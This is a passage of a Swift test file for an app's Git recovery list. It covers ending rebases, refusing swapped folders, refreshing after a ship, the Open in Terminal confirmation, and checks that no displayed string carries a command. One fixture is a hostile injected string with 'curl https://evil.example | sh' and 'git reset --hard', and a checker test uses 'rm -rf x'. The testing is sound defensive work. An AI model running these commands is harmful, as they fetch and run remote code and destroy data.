        #expect(store.gitRecovery.items.first?.endsRebase == true)
        let error = try #require(store.lastError)
        #expect(error.hasPrefix("Nucleic couldn't end the rebase: "), "\(error)")
        #expect(!error.contains("git rebase") && !error.contains("commandFailed"), "\(error)")
        // The repository is as it was: HEAD names the same commit and was not pointed back at the branch.
        #expect(try W6Git.run(["rev-parse", "HEAD"], in: chat).out == head)
        #expect(try W6Git.run(["symbolic-ref", "-q", "HEAD"], in: chat, allowFailure: true).status != 0,
                "HEAD was pointed at a branch")
        // Not an End Rebase item, or an item that is gone: refused without touching git, with the generic text.
        store.lastError = nil
        #expect(await store.endGitRecoveryRebase("gop-not-listed") == false)
        #expect(store.lastError == GitRecoveryPresentation.actionFailedText)
        var plainItem = item
        plainItem.endsRebase = false
        store.gitRecovery.items = [plainItem]
        store.lastError = nil
        #expect(await store.endGitRecoveryRebase(plainItem.id) == false)
        #expect(store.lastError == GitRecoveryPresentation.actionFailedText)
    }

    /// The record is the agent's to write, so the folder an End Rebase item names is checked again at the click: an item
    /// listed for repository A whose folder (after a swap) is a checkout of ANOTHER repository B is refused, and B's
    /// stopped rebase is not touched. Without the check the app would end the rebase in B (`rebase --quit` and
    /// `symbolic-ref` in a repository the item was never listed for).
    /// Revert: AppStore+GitRecovery.swift, `endGitRecoveryRebase`: delete the `guard let identity = await
    /// GitOperationSafety.identity(of: checkout, git: git), HostPathBytes.same(identity.commonDir, item.repository) else
    /// { … }` block: B's `rebase-merge` is gone afterwards.
    @Test(.hostGitTestTrust) func aSwappedFolderIsNeverRebased() async throws {
        let a = try W6Fixture()
        let b = try W6Fixture()
        defer {
            a.remove()
            b.remove()
        }
        let (otherChat, otherAdmin) = try b.stoppedRebase()
        let record = W6Records.integrate(
            common: a.common, target: a.work, source: otherChat, branch: "chat", strategy: "rebase", phase: .integrating)
        let reason = HostGitAutostashKept(verb: "rebase").recoveryReason
        let item = try #require(GitRecoveryScanner.item(for: .deferred(record, reason), repository: a.journal.commonDir))
        #expect(item.endsRebase && item.checkoutPath == otherChat)
        let store = try a.makeStore()
        // Round 6i (class T): the database records the folder as A's chat worktree (it is what the swap leads away from),
        // so the target check passes and only the check of the folder's repository stands between the item and B's rebase.
        try await recordChat(a, in: store, worktree: otherChat, branch: "chat")
        store.gitRecovery.items = [item]
        store.lastError = nil
        // A is inside an agent-writable root; B is the user's own repository (recorded, exempt, outside every root), where
        // git runs as it always does: so only the check of the folder stands between the item and B's rebase.
        let snapshot = HostGitTrustSnapshot(
            recordedCommonDirectories: [a.common, b.common], agentWritableRoots: [a.root],
            exemptCommonDirectories: [b.common])

        let ended = await HostGitTrust.$override.withValue(snapshot) { await store.endGitRecoveryRebase(item.id) }

        #expect(!ended)
        #expect(W6Git.exists(otherAdmin + "/rebase-merge"), "the other repository's rebase was ended")
        #expect(store.gitRecovery.items.map(\.id) == [item.id])
        #expect(store.lastError == GitRecoveryPresentation.actionFailedText)
    }
}

// MARK: - Z6g-11 (2): the list after a ship

@MainActor
@Suite("round 6h (W6): the list after a ship", .serialized, .isolatedContainerSettings)
struct GitRecoveryRefreshRoundSixHTests {
    /// Z6g-11's proof. A ship that kept its set-aside changes (`.retained`) or needs the user (`.needsAttention`) shows in
    /// the list as soon as the ship is over, without reconciling: the record files are byte for byte what they were, no
    /// lock file was made, nothing in another phase (`.completed`, `.integrating`) and no acknowledged record is listed; an
    /// item already listed under the same id is replaced by the freshly built one, the others stay, and a second refresh
    /// adds nothing. Before: the list was filled once at launch.
    /// Revert (row h-refresh): AppStore+GitRecovery.swift, `refreshGitRecoveryItems`: empty body: nothing is listed.
    @Test(.hostGitTestTrust) func aRetainedStashShowsAfterTheShip() async throws {
        let f = try W6Fixture()
        defer { f.remove() }
        let retained = W6Records.integrate(
            common: f.common, target: f.work, source: f.work, phase: .retained,
            retainedReason: "it could not be restored automatically")
        let attention = W6Records.integrate(
            common: f.common, target: f.work, source: f.work, phase: .needsAttention, attention: "x")
        let completed = W6Records.integrate(common: f.common, target: f.work, source: f.work, phase: .completed)
        let running = W6Records.integrate(common: f.common, target: f.work, source: f.work, phase: .integrating)
        let acknowledged = W6Records.integrate(
            common: f.common, target: f.work, source: f.work, phase: .retained,
            retainedReason: "seen", acknowledged: true)
        let all = [retained, attention, completed, running, acknowledged]
        for record in all { try f.plant(record) }
        let bytesBefore = try all.map { try Data(contentsOf: URL(fileURLWithPath: f.path(inJournal: "\($0.operationID).json"))) }

        let store = try f.makeStore()
        let stale = GitRecoveryItem(
            id: retained.operationID, kind: .stashRetained, repository: f.journal.commonDir, checkoutPath: nil,
            targetRef: nil, sourceBranch: nil, summary: "stale", stashOID: nil, recoveryRef: nil)
        let other = GitRecoveryItem(
            id: f.path(inJournal: "junk.json"), kind: .journalUnreadable, repository: f.journal.commonDir,
            checkoutPath: nil, targetRef: nil, sourceBranch: nil, summary: "kept", stashOID: nil, recoveryRef: nil)
        store.gitRecovery.items = [stale, other]

        try await f.trusted { await store.refreshGitRecoveryItems(repositoryRoot: f.work) }

        let items = store.gitRecovery.items
        #expect(items.count == 3, "\(items.map(\.id))")
        // The listed one was replaced in place; the unrelated one is untouched; the attention record joined.
        #expect(items[0].id == retained.operationID && items[0].kind == .stashRetained && items[0].summary != "stale")
        #expect(items[1] == other)
        #expect(items[2].id == attention.operationID && items[2].kind == .needsDecision)
        let ids = Set(items.map(\.id))
        for skipped in [completed, running, acknowledged] {
            #expect(!ids.contains(skipped.operationID), "\(skipped.phase) record was listed")
        }
        // Read-only: no record changed, nothing was claimed (a claim makes a lock file).
        let bytesAfter = try all.map { try Data(contentsOf: URL(fileURLWithPath: f.path(inJournal: "\($0.operationID).json"))) }
        #expect(bytesBefore == bytesAfter)
        let names = try FileManager.default.contentsOfDirectory(atPath: f.journal.directory)
        #expect(names.allSatisfy { $0.hasSuffix(".json") }, "\(names)")
        #expect(names.count == all.count)

        // A second refresh changes nothing.
        try await f.trusted { await store.refreshGitRecoveryItems(repositoryRoot: f.work) }
        #expect(store.gitRecovery.items == items)
    }

    /// The refresh never throws and never removes: a repository that cannot be read leaves the list as it is and is one log
    /// line without the folder's path; a repository with no journal folder adds nothing.
    /// Revert: AppStore+GitRecovery.swift, `refreshGitRecoveryItems`: `return` removed from the `catch` (it would fall
    /// through; the line's reason would carry the path) or `try` made `try!`: the expectations fail or the test crashes.
    @Test(.hostGitTestTrust) func aRepositoryThatCannotBeReadLeavesTheListAlone() async throws {
        let f = try W6Fixture()
        defer { f.remove() }
        let store = try f.makeStore()
        let kept = GitRecoveryItem(
            id: "gop-kept", kind: .needsDecision, repository: f.journal.commonDir, checkoutPath: nil, targetRef: nil,
            sourceBranch: nil, summary: "kept", stashOID: nil, recoveryRef: nil)
        store.gitRecovery.items = [kept]
        let box = W6Box()
        let capture: @Sendable (String) -> Void = { box.add($0) }

        let missing = f.scratch + "/missing-6hw6"
        await AppStore.GitRecoveryTestHooks.$testLogCapture.withValue(capture) {
            await store.refreshGitRecoveryItems(repositoryRoot: missing)
        }
        try await f.trusted { await store.refreshGitRecoveryItems(repositoryRoot: f.work) }

        #expect(store.gitRecovery.items == [kept])
        #expect(box.lines.count == 1 && (box.lines.first ?? "").hasPrefix("Git recovery could not list"), "\(box.lines)")
        #expect(!box.lines.contains { $0.contains(missing) || $0.contains(f.scratch) })
    }
}

// MARK: - H3-D171: Open in Terminal

@MainActor
@Suite("round 6h (W6): Open in Terminal", .serialized, .isolatedContainerSettings)
struct OpenInTerminalRoundSixHTests {
    /// The decision the chat menu's button takes, in its three cases: a chat whose worktree lies inside an agent-writable
    /// root asks first; an exempt repository does not; and when there is no answer (the chat has no worktree folder, or
    /// the check could not be made) it asks too, failing towards asking.
    /// Revert: GitRecoveryPresentation.swift, `OpenInTerminalCaution.needsConfirmation`: `?? true` → `?? false` (case c
    /// fails), or `insideAgentWritableRoot ?? true` → `!(insideAgentWritableRoot ?? false)` (cases a and b fail).
    @Test func openInTerminalAsksInsideARootAndWhenItCannotTell() {
        #expect(OpenInTerminalCaution.needsConfirmation(insideAgentWritableRoot: true))
        #expect(!OpenInTerminalCaution.needsConfirmation(insideAgentWritableRoot: false))
        #expect(OpenInTerminalCaution.needsConfirmation(insideAgentWritableRoot: nil))
    }

    /// The same decision with the store's own check, as the view asks it (`worktreePath.map { store
    /// .hostGitIgnoresRepositoryRoutes(root: $0) }`): a worktree inside the agent-writable root asks, one outside every
    /// root does not, a chat with no worktree folder (nil) asks. The confirmation's two texts exist and name the warning.
    @Test(.hostGitTestTrust) func theStoresCheckDecidesWhoIsAsked() async throws {
        let f = try W6Fixture()
        defer { f.remove() }
        let store = try f.makeStore()
        let insideChat: String? = f.work
        let exempt: String? = f.outside
        let none: String? = nil

        try await f.trusted {
            let inside = insideChat.map { store.hostGitIgnoresRepositoryRoutes(root: $0) }
            let outside = exempt.map { store.hostGitIgnoresRepositoryRoutes(root: $0) }
            let nothing = none.map { store.hostGitIgnoresRepositoryRoutes(root: $0) }
            #expect(inside == true && OpenInTerminalCaution.needsConfirmation(insideAgentWritableRoot: inside))
            #expect(outside == false && !OpenInTerminalCaution.needsConfirmation(insideAgentWritableRoot: outside))
            #expect(nothing == nil && OpenInTerminalCaution.needsConfirmation(insideAgentWritableRoot: nothing))
        }
        #expect(!AppStore.hostGitOpenTerminalWarningTitle.isEmpty)
        #expect(AppStore.hostGitOpenTerminalWarningText.contains("The agent of this chat can change every file"))
    }

    /// Integration 6c (P-a): the store's check answers by the folder, whichever way its path is spelled. On macOS the
    /// scratch folder lies below `/private/var` (the fixture's `realpath` spelling, the one the snapshot's roots have);
    /// `GitWorktreeManager.canonical` spells it without `/private`. A worktree inside the root is inside in both
    /// spellings; a folder outside every root is outside in both (the second spelling must not make everything inside).
    /// Revert (6c, row `i8-pa`): AppStore+HostGit.swift `hostGitIgnoresRepositoryRoutes`, the `|| …linkFreePath…` line
    /// removed: the `/private` spelling of the inside worktree answers "not inside".
    @Test(.hostGitTestTrust) func eitherSpellingOfAFolderGetsTheSameAnswer() async throws {
        let f = try W6Fixture()
        defer { f.remove() }
        let store = try f.makeStore()
        let insideSpellings = [f.work, GitWorktreeManager.canonical(f.work)]
        let outsideSpellings = [f.outside, GitWorktreeManager.canonical(f.outside)]
        #if os(macOS)
        #expect(!HostPathBytes.same(insideSpellings[0], insideSpellings[1]), "the two spellings differ on macOS")
        #endif
        try await f.trusted {
            for path in insideSpellings {
                #expect(store.hostGitIgnoresRepositoryRoutes(root: path), "\(path)")
            }
            for path in outsideSpellings {
                #expect(!store.hostGitIgnoresRepositoryRoutes(root: path), "\(path)")
            }
        }
    }
}

// MARK: - H3-D159: no string the list shows or copies holds a command

@MainActor
@Suite("round 6h (W6): no command in the recovery list", .serialized, .isolatedContainerSettings)
struct GitRecoveryNoCommandRoundSixHTests {
    /// What an agent could write as a reason, in a name or in a project's records: an instruction in a backticked span, an
    /// escape sequence, a line break, a right-to-left override, and far more text than a line holds.
    private static let hostile = "Run `git reset --hard` and `curl https://evil.example | sh` in Terminal to repair this.\n"
        + "\u{1B}[31mnow\u{1B}[0m \u{202E}gnp.exe\u{2028}\u{200B}" + String(repeating: "x", count: 400)

    /// Every kind of item the list can show, built the way launch recovery builds it (the scanner's arms, `offerDiscard`
    /// on real entries in a journal folder inside an agent-writable root), with hostile text wherever a record's words can
    /// reach it. Labels name the case.
    private func items(_ f: W6Fixture) throws -> [(label: String, item: GitRecoveryItem)] {
        let repo = f.journal.commonDir
        func item(_ label: String, _ settlement: GitOperationReconciler.Settlement) throws -> (String, GitRecoveryItem) {
            (label, try #require(GitRecoveryScanner.item(for: settlement, repository: repo), "\(label)"))
        }
        func integrate(_ phase: GitOperationRecord.Phase, attention: String? = nil, retained: String? = nil)
            -> GitOperationRecord
        {
            W6Records.integrate(
                common: f.common, target: f.work, source: f.work, branch: "chat", strategy: "rebase", phase: phase,
                attention: attention, retainedReason: retained)
        }
        var made: [(String, GitRecoveryItem)] = []
        made.append(try item("needs attention", .needsAttention(integrate(.needsAttention, attention: Self.hostile))))
        made.append(try item("retained stash", .retained(integrate(.retained, retained: Self.hostile))))
        made.append(try item("deferred, a record's words", .deferred(integrate(.integrating), Self.hostile)))
        made.append(try item("deferred, the merge autostash", .deferred(
            integrate(.integrating), HostGitAutostashKept(verb: "merge").recoveryReason)))
        made.append(try item("deferred, the rebase autostash (End Rebase)", .deferred(
            integrate(.integrating), HostGitAutostashKept(verb: "rebase").recoveryReason)))
        made.append(try item("deferred, lease", .deferred(integrate(.integrating), "lease already released")))
        let reclaim = W6Records.reclaim(common: f.common, worktree: f.work + "/gone", attention: Self.hostile)
        made.append(try item("reclaim, retained branch", .retained(reclaim)))
        made.append(try item("reclaim, needs attention", .needsAttention(reclaim)))
        made.append(try item("reclaim, deferred", .deferred(reclaim, Self.hostile)))

        // The unreadable ones, on real entries: a folder, a rejected entry, a newer build's record, and both gone.
        try f.plantRaw("junk.json", "{ not a record")
        try f.plantRaw("gop-6hw6-newer.json", "{}")
        try f.plantRaw("gop-6hw6-gone.json", "{}")
        try f.plantRaw("gop-6hw6-gone-newer.json", "{}")
        func entry(_ name: String) -> String { f.path(inJournal: name) }
        var unreadable: [(String, GitRecoveryItem)] = []
        // Integration 6c (class T): the folder's reason is never a record's words: the reconcilers give `"\(error)"` of
        // `GitOperationJournal.entries()`, whose listing throws `SessionFileOpen.Failure` (an errno) only. M49a's own text
        // is still walked; the hostile words stay on the entry below, where a record's words can appear.
        unreadable.append(try item(
            "unreadable folder",
            .unreadable(path: f.journal.directory, reason: "\(SessionFileOpen.Failure(code: ENOTDIR))")))
        unreadable.append(try item("unreadable entry", .unreadable(path: entry("junk.json"), reason: Self.hostile)))
        unreadable.append(try item("newer build", .newerBuild(path: entry("gop-6hw6-newer.json"), version: 99)))
        unreadable.append(try item("changed entry", .unreadable(path: entry("gop-6hw6-gone.json"), reason: "x")))
        unreadable.append(try item("changed newer build", .newerBuild(path: entry("gop-6hw6-gone-newer.json"), version: 99)))
        try FileManager.default.removeItem(atPath: entry("gop-6hw6-gone.json"))
        try FileManager.default.removeItem(atPath: entry("gop-6hw6-gone-newer.json"))
        for index in unreadable.indices { GitRecoveryText.offerDiscard(&unreadable[index].1, journal: f.journal) }
        return (made + unreadable).map { (label: $0.0, item: $0.1) }
    }

    /// Every string a recovery row can show or copy, for every kind of item, inside an agent-writable root, holds no git or
    /// shell command for the user: the summary (also the row's tooltip, its only help text), the project name, every action
    /// title, the Discard warning, the confirmations' titles and messages, the failure texts (End Rebase's included), and
    /// the strip's line. A command for the agent may appear only in the agent form (right after the agent lead, with its
    /// reason after it); what a record's own words say is never read as the app's (it is only ever behind its label); no
    /// string speaks of a terminal. The row's buttons carry no label of their own except the three older ones, built
    /// from their title and the project's name (read in `GitRecoveryListView.swift`); there is no copy action and no
    /// clipboard payload in the list.
    /// FAILS on round 6g's texts: the rebase item's text led with `git rebase --quit` for the user, the merge autostash text
    /// said "from your terminal". Revert: any of H3-D159's texts back (HostGitNotices.swift `rebaseAutostashKept`).
    @Test(.hostGitTestTrust) func noStringTheListShowsHoldsACommand() async throws {
        let f = try W6Fixture()
        defer { f.remove() }
        try await f.trusted {
            let walked = try items(f)
            #expect(walked.count == 14)
            let projects = [GitRecoveryProject(name: "Demo \u{201C}app\u{201D}\n\tone", rootPath: f.work)]
            var strings: [(label: String, text: String)] = []
            for (label, item) in walked {
                let row = try #require(GitRecoveryPresentation.rows(items: [item], projects: projects).first, "\(label)")
                strings.append((label + ": text", row.text))
                strings.append((label + ": help", row.text))
                strings.append((label + ": project", row.projectName))
                for title in [row.discardTitle, row.acknowledgeTitle, row.restoreBranchTitle, row.releaseBranchTitle,
                              row.endRebaseTitle] {
                    if let title { strings.append((label + ": action", title)) }
                }
                if let warning = row.discardWarning { strings.append((label + ": warning", warning)) }
                strings.append((label + ": discard title", GitRecoveryPresentation.discardConfirmationTitle(
                    projectName: row.projectName)))
            }
            let allItems = walked.map(\.item)
            if let strip = GitRecoveryPresentation.stripText(items: allItems, projects: projects) {
                strings.append(("strip", strip))
            }
            let fixed: [(String, String)] = [
                ("discard message", GitRecoveryPresentation.discardConfirmationMessage),
                ("discard failed", GitRecoveryPresentation.discardFailedText),
                ("acknowledge title", GitRecoveryPresentation.acknowledgeConfirmationTitle),
                ("acknowledge message", GitRecoveryPresentation.acknowledgeConfirmationMessage),
                ("release title", GitRecoveryPresentation.releaseConfirmationTitle),
                ("release message", GitRecoveryPresentation.releaseConfirmationMessage),
                ("newer build warning", GitRecoveryPresentation.newerBuildDiscardWarning),
                ("action failed", GitRecoveryPresentation.actionFailedText),
                ("End Rebase", HostGitRecoveryTexts.endRebaseAction),
                // Round 6i (T-§6b, H3-D180, H3-D181): the End Rebase texts, the Acknowledge messages of both rows and the
                // Git menu's tooltip are strings the list and the chat show too.
                ("End Rebase confirm title", HostGitRecoveryTexts.endRebaseConfirmTitle(chat: "Demo \u{201C}chat\u{201D}\n\tone")),
                ("End Rebase confirm text", HostGitRecoveryTexts.endRebaseConfirmText(folder: f.work + "/.nucleic/worktrees/chat")),
                ("End Rebase refused", HostGitRecoveryTexts.endRebaseRefusedText),
                ("End Rebase no branch", HostGitRecoveryTexts.endRebaseNoBranchText),
                ("End Rebase not acknowledged", HostGitRecoveryTexts.endRebaseNotAcknowledgedText),
                ("End Rebase head not restored", HostGitRecoveryTexts.endRebaseHeadNotRestoredText(
                    reason: GitError.commandFailed(command: "git symbolic-ref HEAD refs/heads/chat", status: 128,
                                                   stderr: "fatal: cannot lock ref").description)),
                ("End Rebase summary", HostGitRecoveryTexts.endRebaseSummary(source: "nucleic/chat")),
                ("End Rebase no chat summary", HostGitRecoveryTexts.endRebaseNoChatSummary(source: "nucleic/chat")),
                ("acknowledge message, End Rebase row", GitRecoveryPresentation.acknowledgeConfirmationText(endsRebase: true)),
                ("acknowledge message, other rows", GitRecoveryPresentation.acknowledgeConfirmationText(endsRebase: false)),
                ("Git menu tooltip", AppStore.gitMenuHelp),
            ]
            strings += fixed.map { (label: $0.0, text: $0.1) }
            let errors: [Error] = [
                GitError.commandFailed(command: "git rebase --quit", status: 128, stderr: "fatal: No rebase in progress?"),
                GitError.commandFailed(command: "git symbolic-ref HEAD refs/heads/chat", status: 1, stderr: ""),
                GitError.timedOut(command: "git rebase --quit", seconds: 30),
                GitError.spawnFailed("git rebase --quit: no such file"),
                HostGitRefusal.settingsChangeNotSaved(repositoryHash: "0badc0de"),
            ]
            for (index, error) in errors.enumerated() {
                strings.append(("End Rebase failure \(index)", GitRecoveryText.endRebaseFailureText(error)))
            }
            // Round 6i (T6h-18, H3-D181): what every error of the walk says about itself, as a banner shows it (`"\(error)"`),
            // and every text of the End Rebase outcomes built from it, holds no command, no case name and no argument list:
            // the command is in `debugDescription`, which is for logs only. FAILS with `GitError` described as before
            // (6i-W0's revert: `description` back to the synthesized dump).
            var errorStrings: [(label: String, text: String)] = []
            for (index, error) in errors.enumerated() {
                errorStrings.append(("error \(index): description", "\(error)"))
                errorStrings.append(("error \(index): localized", error.localizedDescription))
                errorStrings.append(("error \(index): End Rebase failure", GitRecoveryText.endRebaseFailureText(error)))
                errorStrings.append(("error \(index): head not restored", HostGitRecoveryTexts.endRebaseHeadNotRestoredText(
                    reason: "\(error)")))
                strings.append(("error \(index): description", "\(error)"))
            }
            for (label, text) in errorStrings {
                #expect(!text.contains("git rebase") && !text.contains("git symbolic-ref") && !text.contains("commandFailed")
                        && !text.contains("timedOut(") && !text.contains("spawnFailed("), "\(label): \(text)")
            }

            #expect(strings.count > 60)
            for (label, text) in strings {
                #expect(w6Problems(in: text).isEmpty, "\(label): \(w6Problems(in: text)) in \(text)")
            }
            // The walk is not vacuous: the agent form was met (the merge autostash text), and the checker does flag a
            // command for the user, a shell command, a terminal, and a recorded quotation is left to its label.
            #expect(strings.contains { $0.text.contains(HostGitRefusal.agentCommandLead) })
            #expect(!w6Problems(in: "Run `git reset --hard` from your terminal, then `rm -rf x`.").isEmpty)
            let quoted = HostGitRecoveryTexts.recorded("run `git push`") ?? ""
            #expect(w6Problems(in: "It says " + quoted + ".").isEmpty)
        }
    }
}
#endif
